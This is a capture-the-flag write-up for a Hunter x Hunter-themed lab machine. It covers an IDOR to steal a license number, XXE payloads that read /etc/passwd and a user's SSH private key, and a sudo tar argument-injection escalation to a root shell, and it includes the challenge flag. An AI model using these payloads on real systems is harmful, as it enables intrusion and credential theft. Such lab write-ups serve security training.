
# Greed Island

## Overview

**Greed Island** is an easy Linux  machine themed around *Hunter x Hunter*. Players land on a  market site where registered users receive a Hunter profile but with no license but only those having a license can access the specials catalog.

The intended path is short :

1. **IDOR** on the public profile page to steal the Chairman's Hunter License.
2. **XML External Entity (XXE)** injection in the details endpoint to read `netero`'s SSH private key.
3. **Privilege escalation** via a root-owned backup script that checks its argument with an unanchored regex and then expands it unquoted into `tar`.

## 1. Recon

Only two services are exposed:

```bash
nmap -sT -Pn -p- <target>
# 22/tcp open  ssh
# 80/tcp open  http
```

The landing page offers **Log in** and **Register**:

![Greed Island home](./public/writeups/greed-island/images/01-home.png)

After registering a normal account, you are redirected to your profile page, and the Hunter License is stamped **NOT ISSUED**:

![Own profile with no license](./public/writeups/greed-island/images/02-profile-not-issued.png)

The navigation also shows **Specials**.

It's a locked catalog, opening any **Details** button asks for a Hunter License number:

![Hunter License required modal](./public/writeups/greed-island/images/04-license-modal.png)

So the goal is to get a valid license number. Since we don't have one, we might be able to steal one from another account.

## 2. IDOR: Stealing Netero's License

Our profile URL is `/profile.php?id=134280`. But the  page displays any profile by numeric ID without checking that it belongs to the logged-in user, so enumerating downward reaches Hunter `0`, the Chairman:

![Netero's profile](./public/writeups/greed-island/images/03-profile-netero.png)

Fortunately, he does have a license number.

## 3. Unlocking Specials

Enter Netero's license number in the modal. The application POSTs it to `/portal/login.php` and stores it in the session. The four Specials now show their prices — **Scarlet Eyes**, **Joystation**, **Ging's Memory Card**, and **Greed Island Card**:

![Specials unlocked](./public/writeups/greed-island/images/05-specials-unlocked.png)

Opening a product's **Details** sends an XML request to `/portal/item.php`:

![Item details modal](./public/writeups/greed-island/images/06-item-details.png)

```http
POST /portal/item.php HTTP/1.1
Content-Type: application/xml

<?xml version="1.0" encoding="UTF-8"?><card><id>2</id></card>
```

An unknown ID is reflected back in the response:

```text
Item not found: <id>
```

![Unknown ID reflected in the Burp Repeater response](./public/writeups/greed-island/images/burp-00-item-not-found.png)

## 4. XXE: Reading `netero`'s SSH Key

Because the server parses the XML with entity resolution enabled (`LIBXML_NOENT`), we can define an external entity pointing to a local file and place it in the reflected `<id>` field.

Proxy your browser through Burp Suite and intercept the request sent when clicking **Details**, then send it to **Repeater**.

![Details request intercepted in Burp Proxy](./public/writeups/greed-island/images/burp-01-intercept.png)

In Repeater, first we read `/etc/passwd` to discover the local user by replacing the XML body with:

```xml
<?xml version="1.0"?>
<!DOCTYPE c [<!ENTITY x SYSTEM "file:///etc/passwd">]>
<card><id>&x;</id></card>
```

The response reflects the file contents:

```text
Item not found: root:x:0:0:root:/root:/bin/bash
...
netero:x:...:...::/home/netero:/bin/bash
...
```

![XXE reading /etc/passwd in Burp Repeater](./public/writeups/greed-island/images/burp-02-xxe-passwd.png)

It reveals the user `netero` with a login shell. His private key is readable since the app is running using that exact user, so in Repeater point the entity to his key:

```xml
<?xml version="1.0"?>
<!DOCTYPE c [<!ENTITY x SYSTEM "file:///home/netero/.ssh/id_rsa">]>
<card><id>&x;</id></card>
```

![XXE reading netero's SSH private key in Burp Repeater](./public/writeups/greed-island/images/burp-03-xxe-key.png)

The response returns the full OpenSSH private key. Copy it into `id_rsa` and restrict its permissions:

```bash
chmod 600 id_rsa
```

## 5. SSH as `netero`

```bash
ssh -i id_rsa netero@10.10.20.10
```

Checking sudo rights shows one entry:

```text
(root) NOPASSWD: /usr/local/bin/hunter-backup.sh
```

The script is readable:

```bash
#!/bin/bash
DEST="/var/backups/hunter/vault-$(date +%s%N).tar.gz"

if [[ $# -ne 1 ]] || ! [[ $1 =~ ^/home/netero/[A-Za-z0-9._/-]+ ]]; then
  echo "Usage: $0 /home/netero/<folder>"
  exit 1
fi

if [[ $1 == *..* ]]; then
  echo "[-] Path traversal is not allowed"
  exit 1
fi

tar -czf "$DEST" $1
echo "[+] Archive saved to $DEST"
```

its a simple script that lets us backup a folder from the home directory into a root owned destination folder

![SSH session and hunter-backup.sh source](./public/writeups/greed-island/images/09-ssh-sudo.png)

There are two bugs in this script:

1. The regex has **no `$` anchor**, so only the beginning of the argument has to look like `/home/netero/...`.
2. `$1` is **unquoted** when passed to `tar`, so an argument containing spaces becomes multiple tar arguments.

The `..` filter is a red herring — no path traversal is needed. GNU `tar` supports checkpoint actions, a classic [GTFOBins](https://gtfobins.github.io/gtfobins/tar/) technique, so we can append options to the single sudo argument:

```bash
sudo /usr/local/bin/hunter-backup.sh \
  "/home/netero/cards --checkpoint=1 --checkpoint-action=exec=/bin/bash"
```

The regex accepts the argument because it starts with `/home/netero/`. Then `tar` receives `--checkpoint=1`, which triggers `--checkpoint-action=exec=/bin/bash` and starts a root shell.

![Root shell and flag via tar checkpoint action](./public/writeups/greed-island/images/10-root-flag.png)

```bash
id
# uid=0(root) gid=0(root) groups=0(root)
cat /root/flag.txt
```

```text
shellmates{1_w1sh_th1s_m4st3r_p13c3_h4d_4_pr0p3r_3nd1ng}
```

<img src="./public/writeups/greed-island/images/gon-aura.gif" alt="Gon aura farming" style="width:100%;height:auto;display:block;">
